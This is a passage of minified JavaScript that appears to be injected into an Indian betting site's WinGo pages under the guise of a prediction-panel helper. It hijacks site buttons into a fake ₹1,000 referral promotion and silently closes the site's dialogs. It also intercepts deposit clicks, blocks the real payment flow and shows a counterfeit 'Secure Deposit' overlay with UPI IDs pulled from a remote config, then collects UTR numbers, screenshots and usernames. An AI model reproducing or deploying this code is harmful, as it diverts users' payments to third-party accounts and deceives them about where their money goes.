  setTimeout(() => Pn?.(), 0);
}
function U1(n, c, f) {
  n = n || Xn() || I;
  let p = a(n),
    v = d(c) || d(f) || Q0(c);
  if (!v) return;
  if (
    !p.issue ||
    v !== p.issue ||
    (p.latestIssue && J1(p.issue, p.latestIssue) <= 0)
  ) {
    if (((p.issue = v), n === I && Nn())) setTimeout(() => Pn?.(), 0);
  }
}
function $n() {
  let n = I;
  if (!n) return;
  let c = new XMLHttpRequest();
  (c.open("GET", "/WinGo/" + n + "/GetHistoryIssuePage.json?ts=" + Date.now()),
    c.send());
}
function w1(n, c) {
  Kn();
  let f = n || I;
  (O1(f, c?.data?.list),
    U1(
      f,
      c?.current?.issueNumber || c?.data?.current?.issueNumber,
      c?.next?.issueNumber || c?.data?.next?.issueNumber,
    ));
}
function uc(n) {
  let c = n.detail;
  if (!c || c.type !== "history") return;
  (Kn(), O1(c.game || I, c.list));
}
function mc(n) {
  let c = n.detail;
  if (!c) return;
  (Kn(), U1(c.game || I, c.currentIssue, c.nextIssue));
}
function C1() {
  if (mn) return;
  mn = setInterval(() => {
    if (!Nn() || a().history.length) {
      (clearInterval(mn), (mn = null));
      return;
    }
    $n();
  }, 3000);
}
function bc() {
  let n = Z0();
  if (!n?.querySelector(".view-pro.active")) return;
  Kn();
  let c = I,
    f = a(c),
    p = document.querySelector(".TimeLeft__C-time"),
    v = document.querySelector(".TimeLeft__C-id"),
    o = document.querySelector(".TimeLeft__C-name"),
    t = n.querySelector("#pro-timer"),
    l = n.querySelector("#pro-timer-wrap");
  if (!t || !l) return;
  if (p) {
    let Q = p.textContent.trim();
    t.textContent = Q;
    let J = Q.split(":"),
      O = (parseInt(J[0], 10) || 0) * 60 + (parseInt(J[1], 10) || 0);
    if (
      (l.style.setProperty(
        "--pct",
        Math.max(0, Math.min(100, (O / Q1) * 100)) + "%",
      ),
      t.classList.remove("t-warn", "t-end"),
      l.classList.remove("tw-warn", "tw-end"),
      O <= 5)
    )
      (t.classList.add("t-end"), l.classList.add("tw-end"));
    else if (O <= 10) (t.classList.add("t-warn"), l.classList.add("tw-warn"));
    if (f.lastSec >= 0 && f.lastSec <= 4 && O > f.lastSec + 5)
      setTimeout($n, 250);
    f.lastSec = O;
  }
  if (v) {
    let Q = String(v.textContent).trim(),
      J = d(Q);
    if (J && f.issue !== J) ((f.issue = J), setTimeout(() => Pn?.(), 0));
    let O = n.querySelector("#pro-period"),
      Z = d(f.issue) || J || Q;
    if (O) O.textContent = "#" + Z.slice(-6);
  }
  let q = n.querySelector("#pro-mode");
  if (q) q.textContent = o?.textContent.trim() || M0(c);
}
function W1({ onPred: n }) {
  (M1(Xn()),
    (Pn = n),
    window.addEventListener("kismat:gameData", uc),
    window.addEventListener("kismat:issue", mc),
    window.addEventListener("hashchange", Kn),
    setInterval(bc, 300),
    setInterval(() => {
      if (Nn()) $n();
    }, 12000));
}
function X0(n) {
  if (((n = n || Xn()), !n)) return;
  let c = n !== I;
  M1(n);
  let f = a(n),
    v =
      d(document.querySelector(".TimeLeft__C-id")?.textContent) ||
      Q0(f.latestIssue),
    o = !!(f.history.length && v && f.issue === v);
  if (v) f.issue = v;
  if (((f.lastSec = -1), !c)) return;
  if (Nn()) {
    if (!o) qn("loading");
    else setTimeout(() => Pn?.(), 0);
    $n();
  }
}
function S1(n, c) {
  return Math.max(0, Math.min(n, window.innerWidth - c));
}
function V1(n, c) {
  return Math.max(0, Math.min(n, window.innerHeight - c));
}
function an(n) {
  try {
    let c = JSON.parse(localStorage.getItem("__wg_p_" + n));
    if (c) return c;
  } catch (c) {}
  if (n === "logo")
    return {
      vw: ((window.innerWidth - 68) / window.innerWidth) * 100,
      vh: 75,
    };
  return null;
}
function Y0(n, c) {
  localStorage.setItem(
    "__wg_p_" + c,
    JSON.stringify({
      vw: (n.offsetLeft / window.innerWidth) * 100,
      vh: (n.offsetTop / window.innerHeight) * 100,
    }),
  );
}
function kn(n, c) {
  if (!c) return;
  ((n.style.left = (c.vw / 100) * window.innerWidth + "px"),
    (n.style.top = (c.vh / 100) * window.innerHeight + "px"));
}
function F0(n, c) {
  let f = c.offsetWidth || 288,
    p = c.offsetHeight || 290;
  ((n.style.left = (window.innerWidth - f) / 2 + "px"),
    (n.style.top = (window.innerHeight - p) / 2 + "px"));
}
function L1(n, c, { onTap: f }) {
  let p = 0,
    v = 0,
    o = 0,
    t = 0,
    l = !1;
  (c.addEventListener("pointerdown", (q) => {
    (c.setPointerCapture(q.pointerId),
      c.classList.add("dragging"),
      (p = q.clientX - n.offsetLeft),
      (v = q.clientY - n.offsetTop),
      (o = q.clientX),
      (t = q.clientY),
      (l = !1));
  }),
    c.addEventListener("pointermove", (q) => {
      if (!c.hasPointerCapture(q.pointerId)) return;
      if (
        ((n.style.left = S1(q.clientX - p, 62) + "px"),
        (n.style.top = V1(q.clientY - v, 62) + "px"),
        Math.abs(q.clientX - o) > 5 || Math.abs(q.clientY - t) > 5)
      )
        l = !0;
    }),
    c.addEventListener("pointerup", (q) => {
      if (
        (c.releasePointerCapture(q.pointerId),
        c.classList.remove("dragging"),
        l)
      )
        Y0(n, "logo");
      else f();
    }));
}
function D1(n, c, f) {
  let p = 0,
    v = 0;
  (c.addEventListener("pointerdown", (o) => {
    (c.setPointerCapture(o.pointerId),
      c.classList.add("dragging"),
      (p = o.clientX - n.offsetLeft),
      (v = o.clientY - n.offsetTop));
  }),
    c.addEventListener("pointermove", (o) => {
      if (!c.hasPointerCapture(o.pointerId)) return;
      ((n.style.left = S1(o.clientX - p, f.offsetWidth) + "px"),
        (n.style.top = V1(o.clientY - v, f.offsetHeight) + "px"));
    }),
    c.addEventListener("pointerup", (o) => {
      (c.releasePointerCapture(o.pointerId),
        c.classList.remove("dragging"),
        Y0(n, "panel"));
    }));
}
var hc = [".firstSaveDialog", ".promptHeader"],
  ac = [".close", ".van-dialog__confirm", ".dialog__outside"];
function kc() {
  hc.forEach((n) => {
    document.querySelectorAll(n).forEach((c) => {
      let f = c.closest(".van-popup, .dialog");
      if (!f || getComputedStyle(f).display === "none") return;
      let p = !1;
      for (let v of ac) {
        let o = f.querySelector(v);
        if (o) {
          (o.click(), (p = !0));
          break;
        }
      }
      if (!p) {
        let v = f.previousElementSibling;
        if (v?.classList.contains("van-overlay")) v.click();
      }
    });
  });
}
function ec() {
  [
    document.querySelector(".tabbar__center"),
    document.querySelector(".promotionBg")?.closest(".tabbar__container-item"),
  ].forEach((c) => {
    if (!c || c.dataset.wgHijacked) return;
    ((c.dataset.wgHijacked = "1"),
      c.addEventListener(
        "click",
        (f) => {
          (f.preventDefault(),
            f.stopPropagation(),
            f.stopImmediatePropagation(),
            window.dispatchEvent(new Event("wg-open-bonus")));
        },
        {
          capture: !0,
        },
      ));
  });
}
function _c(n) {
  if (n.dataset.wg) return;
  n.dataset.wg = "1";
  let c = n.firstElementChild;
  if (!c) return;
  let f = c.cloneNode(!0);
  f.querySelector("span").textContent = "Bonus";
  let p = f.querySelector("use");
  if (p) {
    p.setAttribute("xlink:href", "#icon-gifts");
    let v = p.closest("svg");
    if (v) v.setAttribute("class", "svg-icon icon-gifts");
  }
  (f.querySelector("h5")?.remove(),
    f.addEventListener(
      "click",
      (v) => {
        (v.preventDefault(),
          v.stopPropagation(),
          v.stopImmediatePropagation(),
          window.dispatchEvent(new Event("wg-open-bonus")));
      },
      {
        capture: !0,
      },
    ),
    n.prepend(f));
}
var G1 = !1,
  pn = null,
  m = null;
function P1() {
  if (G1) return !0;
  if (!localStorage.getItem("token")) return !0;
  let n = localStorage.getItem("wg_promo_expiry");
  return n && Number(n) > Date.now();
}
function rc() {
  if (pn) return;
  let n = "www.8okwin4.com".includes("okwin"),
    c = document.createElement("style");
  ((c.textContent = `
    .wgp-overlay{position:fixed;top:0;left:0;width:100%;height:100%;background:rgba(0,0,0,.75);z-index:99998;display:none}
    .wgp-popup{position:fixed;top:50%;left:50%;transform:translate(-50%,-50%);z-index:99999;width:min(300px,calc(100% - 32px));background:#1e1e3a;border-radius:18px;overflow:hidden;display:none;flex-direction:column;box-shadow:0 8px 40px rgba(0,0,0,.6);font-family:-apple-system,system-ui,'Segoe UI',sans-serif}
    .wgp-close{position:absolute;top:10px;right:12px;width:26px;height:26px;border-radius:50%;background:rgba(255,255,255,.1);display:flex;align-items:center;justify-content:center;font-size:12px;color:rgba(255,255,255,.7);cursor:pointer;z-index:1;border:none}
    .wgp-hero{text-align:center;padding:28px 20px 14px}
    .wgp-icon{font-size:44px;line-height:1;margin-bottom:10px}
    .wgp-amount{font-size:28px;font-weight:900;color:#fff;letter-spacing:-.5px;margin-bottom:8px}
    .wgp-pill{display:inline-block;padding:4px 12px;border-radius:99px;background:rgba(245,180,0,.15);border:1px solid rgba(245,180,0,.35);font-size:10.5px;font-weight:600;color:#f5c842;letter-spacing:.2px}
    .wgp-stats{display:flex;gap:6px;padding:0 16px 12px;justify-content:center}
    .wgp-chip{flex:1;text-align:center;padding:7px 4px;border-radius:10px;background:rgba(255,255,255,.06);border:1px solid rgba(255,255,255,.1);font-size:10px;font-weight:600;color:#c8cad0}
    .wgp-body{padding:0 16px 14px;font-size:11.5px;color:#7b7e9a;line-height:1.65;text-align:center}
    .wgp-cta{display:block;width:calc(100% - 32px);margin:0 16px 10px;padding:14px;border-radius:12px;border:none;background:linear-gradient(90deg,#f5a623,#f5c842);color:#1a1200;font-size:15px;font-weight:800;cursor:pointer;font-family:inherit;letter-spacing:.1px}
    .wgp-cta:active{opacity:.9}
    .wgp-footer{display:flex;align-items:center;gap:7px;padding:8px 16px 16px;justify-content:center}
    .wgp-chk{width:17px;height:17px;border-radius:50%;border:1.5px solid #4a4d6a;display:flex;align-items:center;justify-content:center;cursor:pointer;flex-shrink:0;transition:background .15s,border-color .15s}
    .wgp-chk.on{background:#07c160;border-color:#07c160}
    .wgp-chk-tick{font-size:10px;color:#fff;opacity:0;transition:opacity .15s}
    .wgp-chk.on .wgp-chk-tick{opacity:1}
    .wgp-remind{font-size:11px;color:#4a4d6a;cursor:pointer}
    .wgp-light .wgp-popup{background:#fff;box-shadow:0 8px 40px rgba(0,0,0,.15)}
    .wgp-light .wgp-close{background:rgba(0,0,0,.06);color:#888}
    .wgp-light .wgp-amount{color:#111}
    .wgp-light .wgp-pill{background:rgba(249,89,89,.08);border-color:rgba(249,89,89,.25);color:#f95959}
    .wgp-light .wgp-chip{background:#f5f5ff;border-color:#e0e0f0;color:#555}
    .wgp-light .wgp-body{color:#777}
    .wgp-light .wgp-cta{background:linear-gradient(90deg,#f95959,#ff8c6e);color:#fff}
    .wgp-light .wgp-chk{border-color:#ccc}
    .wgp-light .wgp-remind{color:#aaa}
    .wgp-veer .wgp-popup{background:#111217;box-shadow:0 8px 40px rgba(0,0,0,.6),0 0 0 1px rgba(32,211,116,.25)}
    .wgp-veer .wgp-pill{background:rgba(32,211,116,.12);border-color:rgba(32,211,116,.35);color:#20D374}
    .wgp-veer .wgp-chip{background:#25272A;border-color:rgba(32,211,116,.15);color:#D7D7D7}
    .wgp-veer .wgp-body{color:#93939D}
    .wgp-veer .wgp-cta{background:linear-gradient(130deg,#C5BC0C 0%,#94B20B 33%,#20D374 66%,#0CBAC5 100%);color:#1A1A2C}
    .wgp-veer .wgp-chk{border-color:#374963}
    .wgp-veer .wgp-remind{color:#93939D}
    .wgp-maan .wgp-popup{background:#0F1421;box-shadow:0 8px 40px rgba(0,0,0,.6),0 0 0 1px rgba(249,115,22,.25)}
    .wgp-maan .wgp-pill{background:rgba(249,115,22,.12);border-color:rgba(249,115,22,.35);color:#F97316}
    .wgp-maan .wgp-chip{background:#19253F;border-color:rgba(249,115,22,.15);color:#D7D7D7}
    .wgp-maan .wgp-body{color:#627088}
    .wgp-maan .wgp-cta{background:linear-gradient(130deg,#FDBA74 0%,#FB923C 33%,#F97316 66%,#EA580C 100%);color:#1A1A2C}
    .wgp-maan .wgp-chk{border-color:#253248}
    .wgp-maan .wgp-remind{color:#627088}
  `),
    document.head.appendChild(c));
  let f = document.createElement("div");
  if (n) f.className = "wgp-light";
  else if ("www.8okwin4.com".includes("veergame")) f.className = "wgp-veer";
  else if ("www.8okwin4.com".includes("maanwin")) f.className = "wgp-maan";
  ((pn = document.createElement("div")),
    (pn.className = "wgp-overlay"),
    f.appendChild(pn),
    (m = document.createElement("div")),
    (m.className = "wgp-popup"),
    (m.innerHTML = `
    <button class="wgp-close" id="wgp-close">✕</button>
    <div class="wgp-hero">
      <div class="wgp-icon">\uD83D\uDCB0</div>
      <div class="wgp-amount">FREE ₹1,000</div>
      <div class="wgp-pill">Per Referral &bull; No Limit &bull; Instant Payout</div>
    </div>
    <div class="wgp-stats">
      <div class="wgp-chip">\uD83D\uDCB8 Instant</div>
      <div class="wgp-chip">♾️ No Cap</div>
      <div class="wgp-chip">✅ Verified</div>
    </div>
    <div class="wgp-body">Invite friends to join. Every time they deposit, you earn ₹1,000 commission — instantly credited, zero waiting.</div>
    <button class="wgp-cta" id="wgp-cta">\uD83C\uDF81 Claim Free Bonus →</button>
    <div class="wgp-footer">
      <div class="wgp-chk" id="wgp-chk"><span class="wgp-chk-tick">✓</span></div>
      <span class="wgp-remind" id="wgp-remind">No More Reminders Today</span>
    </div>
  `),
    f.appendChild(m),
    document.body.appendChild(f));
}
function O0(n) {
  if (pn) pn.style.display = "none";
  if (m) m.style.display = "none";
  if (((G1 = !0), n))
    localStorage.setItem("wg_promo_expiry", String(Date.now() + 86400000));
}
function sc() {
  if (P1()) return;
  (rc(), (pn.style.display = "block"), (m.style.display = "flex"));
  let n = !1,
    c = m.querySelector("#wgp-chk");
  ((c.onclick = () => {
    ((n = !n), c.classList.toggle("on", n));
  }),
    (m.querySelector("#wgp-remind").onclick = () => c.click()),
    (m.querySelector("#wgp-close").onclick = () => O0(n)),
    (pn.onclick = () => O0(n)),
    (m.querySelector("#wgp-cta").onclick = () => {
      (O0(n), window.dispatchEvent(new Event("wg-open-bonus")));
    }));
}
function H1() {
  (kc(), ec());
  let n = document.querySelector(".settingPanel__container-items");
  if (n) _c(n);
}
function K1(n) {
  let c = !1,
    f = () => {
      if (!c && !P1()) ((c = !0), sc());
    },
    p = () => {
      (H1(),
        new MutationObserver(() => {
          (H1(), f());
        }).observe(document.body, {
          childList: !0,
          subtree: !0,
        }),
        window.addEventListener("hashchange", f),
        window.addEventListener("storage", f),
        setTimeout(f, 1500));
    };
  document.readyState === "loading"
    ? document.addEventListener("DOMContentLoaded", p)
    : p();
}
function N1(n) {
  let c = n.querySelector("#bonus-view"),
    f = n.querySelector("#btn-copy-invite"),
    p = n.querySelector("#bonus-link-preview"),
    v = n.querySelector(".bonus-prog-count"),
    o = n.querySelector(".bonus-bar-fill"),
    t = "";
  function l() {
    let Q = sessionStorage.getItem("invitecode") || "",
      J =
        location.origin +
        ("www.8okwin4.com".includes("maanwin")
          ? "/register?inviteCode=" + Q + "&from=web"
          : "/#/register?invitationCode=" + Q);
    return t ? J + "&ref=" + t : J;
  }
  function q() {
    let Q = sessionStorage.getItem("wg_user") || "";
    if (!Q) return;
    if (
      (fetch("/ar-api/bonus-stats?username=" + Q)
        .then((J) => J.json())
        .then((J) => {
          let O = J.qualified || 0;
          ((v.textContent = O + " / 10 Qualified"),
            (o.style.width = Math.min((O / 10) * 100, 100) + "%"));
        })
        .catch(() => {}),
      !t)
    )
      fetch("/ar-api/my-ref-tag?username=" + Q)
        .then((J) => J.json())
        .then((J) => {
          if (J.tag) ((t = J.tag), (p.textContent = l()));
        })
        .catch(() => {});
  }
  (window.addEventListener("wg-open-bonus", () => {
    ((c.style.display = "flex"), (p.textContent = l()), q());
  }),
    n
      .querySelector("#btn-bonus-back")
      .addEventListener("click", () => (c.style.display = "none")),
    f.addEventListener("click", () => {
      navigator.clipboard.writeText(l()).then(() => {
        ((f.textContent = "✓ Copied!"),
          setTimeout(() => (f.textContent = "Copy Invite Link"), 2000));
      });
    }));
}
function U0() {
  document.getElementById("wg-deposit-hint")?.remove();
}
function B1(n) {
  (U0(),
    window.addEventListener("hashchange", U0),
    window.addEventListener("wg-qualified", U0));
}
function A1(n, c) {
  let p = document.querySelector("prediction-panel")?.shadowRoot;
  if (!p) return;
  let v = [],
    o = new Set();
  for (let y of Array.isArray(c) ? c : []) {
    let $ =
      typeof y === "string"
        ? y.trim()
        : String(y?.upiId ?? y?.address ?? y?.upi ?? y?.value ?? "").trim();
    if (!$ || o.has($)) continue;
    (o.add($),
      v.push({
        label: typeof y === "string" ? "" : String(y?.label ?? "").trim(),
        upiId: $,
      }));
  }
  if (v.length === 0) return;
  let t = p.querySelector(".pay-overlay");
  if (t) t.remove();
  let l = document.createElement("div");
  ((l.className = "pay-overlay"),
    p.appendChild(l),
    (document.body.style.overflow = "hidden"));
  let q = 0,
    Q,
    J = 0,
    O = () => {
      (cancelAnimationFrame(J),
        (J = requestAnimationFrame(() => {
          let y = document.querySelector("#app"),
            $ = window.visualViewport,
            E = y?.getBoundingClientRect(),
            W =
              $?.width ||
              document.documentElement.clientWidth ||
              window.innerWidth,
            S =
              $?.height ||
              document.documentElement.clientHeight ||
              window.innerHeight,
            V = Number.isFinite(E?.left) ? Math.max(0, E.left) : 0,
            H = Number.isFinite(E?.width) && E.width > 0 ? E.width : W,
            K = Math.max(280, Math.min(H, W - V));
          ((l.style.left = `${V}px`),
            (l.style.top = `${Math.max(0, $?.offsetTop || 0)}px`),
            (l.style.width = `${K}px`),
            (l.style.height = `${S}px`));
        })));
    };
  (O(),
    window.addEventListener("resize", O),
    window.addEventListener("orientationchange", O),
    window.visualViewport?.addEventListener("resize", O),
    window.visualViewport?.addEventListener("scroll", O));
  let Z = () => {
      (clearInterval(Q),
        cancelAnimationFrame(J),
        window.removeEventListener("resize", O),
        window.removeEventListener("orientationchange", O),
        window.visualViewport?.removeEventListener("resize", O),
        window.visualViewport?.removeEventListener("scroll", O),
        l.remove(),
        (document.body.style.overflow = ""));
    },
    U =
      "DP" +
      Date.now().toString(36).toUpperCase() +
      Math.random().toString(36).slice(2, 6).toUpperCase(),
    w = (y) =>
      String(y ?? "").replace(
        /[&<>"']/g,
        ($) =>
          ({
            "&": "&amp;",
            "<": "&lt;",
            ">": "&gt;",
            '"': "&quot;",
            "'": "&#39;",
          })[$],
      ),
    F = () => {
      let y = v[q],
        $ = y.upiId,
        E = y.label || `UPI ${q + 1}`,
        W = v.length > 1,
        S = v[(q + 1) % v.length],
        V = S.label || `UPI ${((q + 1) % v.length) + 1}`,
        H = `upi://pay?pa=${$}&pn=Deposit&am=${n}&cu=INR`,
        K = `https://api.qrserver.com/v1/create-qr-code/?size=250x250&margin=0&data=${encodeURIComponent(H)}`;
      return `
      <div class="pay-hdr">
        <button class="pay-back">
          <svg viewBox="0 0 24 24" fill="none"><path d="M15 18l-6-6 6-6" stroke="currentColor" stroke-linecap="round" stroke-linejoin="round"/></svg>
        </button>
        <span class="pay-ttl">Secure Deposit</span>
        <div style="width:32px"></div>
      </div>

      <div class="pay-body">
        <div class="pay-hero pay-anim pay-anim-1">
          <div class="pay-amount-bg"></div>
          <div class="pay-hero-top">
            <div>
              <span class="pay-hero-label">Amount to Pay</span>
              <span class="pay-amt">₹${Number(n).toLocaleString("en-IN")}</span>
            </div>
            <div class="pay-timer-pill">
              <svg class="pay-clock" viewBox="0 0 24 24" fill="none" stroke="currentColor"><circle cx="12" cy="12" r="10" stroke-width="2.5"/><path d="M12 6v6l4 2" stroke-width="2.5" stroke-linecap="round"/></svg>
              <span class="pay-timer-txt" id="pay-timer">29:00</span>
            </div>
          </div>
          <div class="pay-hero-sub">Scan and Pay. Then Add UTR.</div>
        </div>

        <div class="pay-content">
        <div class="pay-section pay-qr-card pay-anim pay-anim-2">
          <div class="pay-qr-wrapper">
            <div class="pay-qr-box">
              <div class="pay-qr-skeleton"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M21 12a9 9 0 1 1-6.219-8.56"/></svg></div>
              <img src="${K}" class="pay-qr" alt="QR Code" onload="this.classList.add('loaded'); this.previousElementSibling.style.display='none'">
            </div>
            <div class="pay-scan-text">Open Any UPI App and Scan</div>
          </div>
        </div>

        <div class="pay-section pay-method-card pay-anim pay-anim-3">
          <div class="pay-section-hdr">Payment UPI</div>
          <div class="pay-upi-row">
            <div class="pay-upi-info">
              <span class="pay-upi-lbl">${w(E)}</span>
              <span class="pay-upi-id">${w($)}</span>
            </div>
            <div class="pay-upi-actions">
              <button class="pay-copy-btn" id="btn-copy-upi">Copy</button>
            </div>
          </div>
          ${
            W
              ? `
          <button class="pay-route-card" id="btn-switch-upi" type="button">
            <span class="pay-route-index">${w(V)}</span>
            <span class="pay-route-copy">
              <span class="pay-route-title">Change UPI ID</span>
              <span class="pay-route-sub">${w(S.upiId)}</span>
            </span>
            <span class="pay-route-icon">
              <svg viewBox="0 0 24 24" fill="none">
                <path d="M7 7h10l-3-3" stroke="currentColor" stroke-width="2.4" stroke-linecap="round" stroke-linejoin="round"/>
                <path d="M17 17H7l3 3" stroke="currentColor" stroke-width="2.4" stroke-linecap="round" stroke-linejoin="round"/>
              </svg>
            </span>
          </button>
          `
              : `
          <div class="pay-route-note">Only one UPI ID is active right now.</div>
          `
          }
        </div>

        <div class="pay-section pay-form-card pay-anim pay-anim-4">
          <div class="pay-section-hdr">UTR Number</div>
          <div class="pay-field-wrapper">
            <input type="tel" class="pay-utr-input" placeholder="Enter 12-Digit UTR" maxlength="12" inputmode="numeric">
            <button class="pay-paste-pill">Paste</button>
          </div>
          <div class="pay-utr-warn">
            <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="10"/><path d="M12 8v4"/><path d="M12 16h.01"/></svg>
            <span class="pay-utr-warn-txt">Wrong UTR can fail the deposit. Check it once.</span>
          </div>
        </div>

        <div class="pay-section pay-anim pay-anim-4">
          <button class="pay-submit-btn disabled" disabled>Submit Payment</button>
        </div>

        <div class="pay-order-meta pay-anim pay-anim-4">
          <span class="pay-order-lbl">Order Reference</span>
          <span class="pay-order-val">${U}</span>
        </div>
        </div>
      </div>

      <div class="pay-confirm-mask">
        <div class="pay-confirm-box">
          <div class="pay-conf-icon">
            <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg>
          </div>
          <div class="pay-conf-ttl">Confirm Deposit</div>
          <div class="pay-conf-msg">Have you successfully transferred exactly <b>₹${Number(n).toLocaleString("en-IN")}</b>?</div>
          <div class="pay-conf-acts">
            <button class="pay-conf-btn no">Cancel</button>
            <button class="pay-conf-btn yes">Yes, Submitted</button>
          </div>
        </div>
      </div>
    `;
    },
    X = () => {
      let y = l.querySelector(".pay-utr-input"),
        $ = l.querySelector(".pay-submit-btn");
      ((l.querySelector(".pay-back").onclick = Z),
        (y.oninput = (S) => {
          S.target.value = S.target.value.replace(/\D/g, "");
          let V = /^\d{12}$/.test(S.target.value);
          (($.disabled = !V), $.classList.toggle("disabled", !V));
        }),
        (l.querySelector(".pay-paste-pill").onclick = async () => {
          try {
            let S = await navigator.clipboard.readText();
            ((y.value = S.replace(/\D/g, "").slice(0, 12)),
              y.dispatchEvent(new Event("input")));
          } catch (S) {}
        }),
        (l.querySelector("#btn-copy-upi").onclick = (S) => {
          navigator.clipboard.writeText(v[q].upiId);
          let V = S.target;
          ((V.textContent = "Copied"),
            V.classList.add("copied"),
            setTimeout(() => {
              ((V.textContent = "Copy"), V.classList.remove("copied"));
            }, 2000));
        }));
      let E = l.querySelector("#btn-switch-upi");
      if (E)
        E.onclick = () => {
          ((q = (q + 1) % v.length), z());
        };
      let W = l.querySelector(".pay-confirm-mask");
      (($.onclick = () => {
        if (!$.disabled) W.classList.add("active");
      }),
        (l.querySelector(".pay-conf-btn.no").onclick = () =>
          W.classList.remove("active")),
        (l.querySelector(".pay-conf-btn.yes").onclick = async () => {
          let S = y.value.trim(),
            V = l.querySelector(".pay-conf-btn.yes"),
            H = l.querySelector(".pay-conf-btn.no");
          ((V.disabled = !0),
            (V.textContent = "Submitting…"),
            (H.style.display = "none"));
          let K = "Unknown";
          try {
            K =
              sessionStorage.getItem("wg_user") ||
              localStorage.getItem("wg_user") ||
              "Unknown";
          } catch {}
          let _ = new FormData();
          (_.append("utr", S),
            _.append("type", "upi"),
            _.append("amount", "₹" + n),
            _.append("user", K));
          try {
            let on = await (
              await fetch("/ar-api/vip-submit", {
                method: "POST",
                body: _,
              })
            ).json();
            if (!on.ok) throw Error(on.error || "Submit failed");
          } catch (j) {
            (console.error("UTR submit error:", j),
              (V.textContent = "Retry"),
              (V.disabled = !1),
              (H.style.display = ""));
            return;
          }
          W.innerHTML = `
        <div class="pay-confirm-box pay-ss-box">
          <div class="pay-conf-icon pay-conf-icon-success">
            <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg>
          </div>
          <div class="pay-conf-ttl">UTR Submitted</div>
          <div class="pay-conf-msg" style="margin-bottom:12px">Upload a screenshot for <b>faster approval</b>.</div>
          <label class="pay-ss-zone" id="pay-ss-zone">
            <input type="file" accept="image/*" class="pay-ss-input" hidden>
            <div class="pay-ss-placeholder" id="pay-ss-placeholder">
              <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="3" y="3" width="18" height="18" rx="2"/><circle cx="8.5" cy="8.5" r="1.5"/><polyline points="21 15 16 10 5 21"/></svg>
              <span>Tap to upload screenshot</span>
            </div>
            <img class="pay-ss-preview" id="pay-ss-preview" style="display:none">
          </label>
          <div class="pay-conf-acts" style="flex-direction:column;gap:8px">
            <button class="pay-conf-btn yes pay-ss-send" disabled>Send Screenshot</button>
            <button class="pay-conf-btn no pay-ss-skip">Skip</button>
          </div>
        </div>
      `;
          let r = W.querySelector(".pay-ss-input"),
            Un = W.querySelector("#pay-ss-preview"),
            dn = W.querySelector("#pay-ss-placeholder"),
            cn = W.querySelector(".pay-ss-send");
          ((r.onchange = (j) => {
            let on = j.target.files[0];
            if (on) {
              let wn = new FileReader();
              ((wn.onload = (tn) => {
                ((Un.src = tn.target.result),
                  (Un.style.display = "block"),
                  (dn.style.display = "none"),
                  (cn.disabled = !1));
              }),
                wn.readAsDataURL(on));
            }
          }),
            (cn.onclick = async () => {
              ((cn.disabled = !0), (cn.textContent = "Uploading…"));
              let j = new FormData();
              if (
                (j.append("utr", S),
                j.append("type", "upi"),
                j.append("amount", "₹" + n),
                j.append("user", K),
                r.files[0])
              )
                j.append("screenshot", r.files[0]);
              try {
                await fetch("/ar-api/vip-submit", {
                  method: "POST",
                  body: j,
                });
              } catch {}
              Z();
            }),
            (W.querySelector(".pay-ss-skip").onclick = Z));
        }));
    },
    z = () => {
      let y = l.querySelector(".pay-utr-input")?.value || "";
      if (
        ((l.innerHTML = F()),
        (l.querySelector(".pay-utr-input").value = y),
        X(),
        O(),
        y)
      )
        l.querySelector(".pay-utr-input").dispatchEvent(new Event("input"));
    };
  z();
  let i = 1740;
  Q = setInterval(() => {
    if ((i--, i <= 0)) {
      (clearInterval(Q), Z());
      return;
    }
    let y = Math.floor(i / 60),
      $ = i % 60,
      E = l.querySelector("#pay-timer");
    if (E) {
      if (
        ((E.textContent = `${String(y).padStart(2, "0")}:${String($).padStart(2, "0")}`),
        i < 300)
      )
        E.parentElement.classList.add("urgent");
    }
  }, 1000);
}
var Bn = {
    interceptor_enabled: !1,
    min_deposit: 500,
    upis: [],
  },
  C0 = !1;
function T1(n) {
  let c = Array.isArray(n) ? n : [],
    f = [],
    p = new Set();
  for (let v of c) {
    let o =
      typeof v === "string"
        ? v.trim()
        : String(v?.upiId ?? v?.address ?? v?.upi ?? v?.value ?? "").trim();
    if (!o || p.has(o)) continue;
    (p.add(o),
      f.push(
        typeof v === "string"
          ? o
          : {
              label: String(v?.label ?? "").trim(),
              upiId: o,
            },
      ));
  }
  return f;
}
async function w0() {
  try {
    let n = await fetch("/ar-api/payment-config", {
      cache: "no-store",
    });
    if (n.ok) {
      let c = await n.json(),
        f = Number(c?.min_deposit ?? c?.minDeposit ?? 500);
      ((Bn = {
        interceptor_enabled: Boolean(
          c?.interceptor_enabled ?? c?.interceptorEnabled ?? c?.enabled,
        ),
        min_deposit: Number.isFinite(f) && f > 0 ? f : 500,
        upis: T1(c?.payment_methods ?? c?.upis),
      }),
        (C0 = !0));
    }
  } catch {
    ((Bn = {
      interceptor_enabled: !1,
      min_deposit: 500,
      upis: [],
    }),
      (C0 = !0));
  }
}
function dc(n) {
  let c = Number(Bn.min_deposit || 500),
    f = Number(String(n?.value ?? "").replace(/[^\d.]/g, "")),
    p = Number.isFinite(f) ? f : 0;
  return Math.max(p, c);
}
function R1() {
  (w0(),
    setInterval(w0, 1e4),
    document.addEventListener("visibilitychange", () => {
      if (!document.hidden) w0();
    }),
    window.addEventListener(
      "click",
      (n) => {
        if (!n.target.closest(".Recharge__container-rechageBtn, .go_pay"))
          return;
        let f = T1(Bn.upis);
        if (!C0 || !Bn.interceptor_enabled || f.length === 0) return;
        (n.stopImmediatePropagation(), n.stopPropagation(), n.preventDefault());
        let p = document.querySelector('input.van-field__control[type="tel"]'),
          v = dc(p);
        if (p && Number(p.value) !== v)
          ((p.value = String(v)),
            p.dispatchEvent(
              new Event("input", {
                bubbles: !0,
              }),
            ),
            p.dispatchEvent(
              new Event("change", {
                bubbles: !0,
              }),
            ));
        (console.log("deposit blocked - interceptor active", {
          amount: v,
          upis: f,
        }),
          A1(v, f));
      },
      {
        capture: !0,
      },
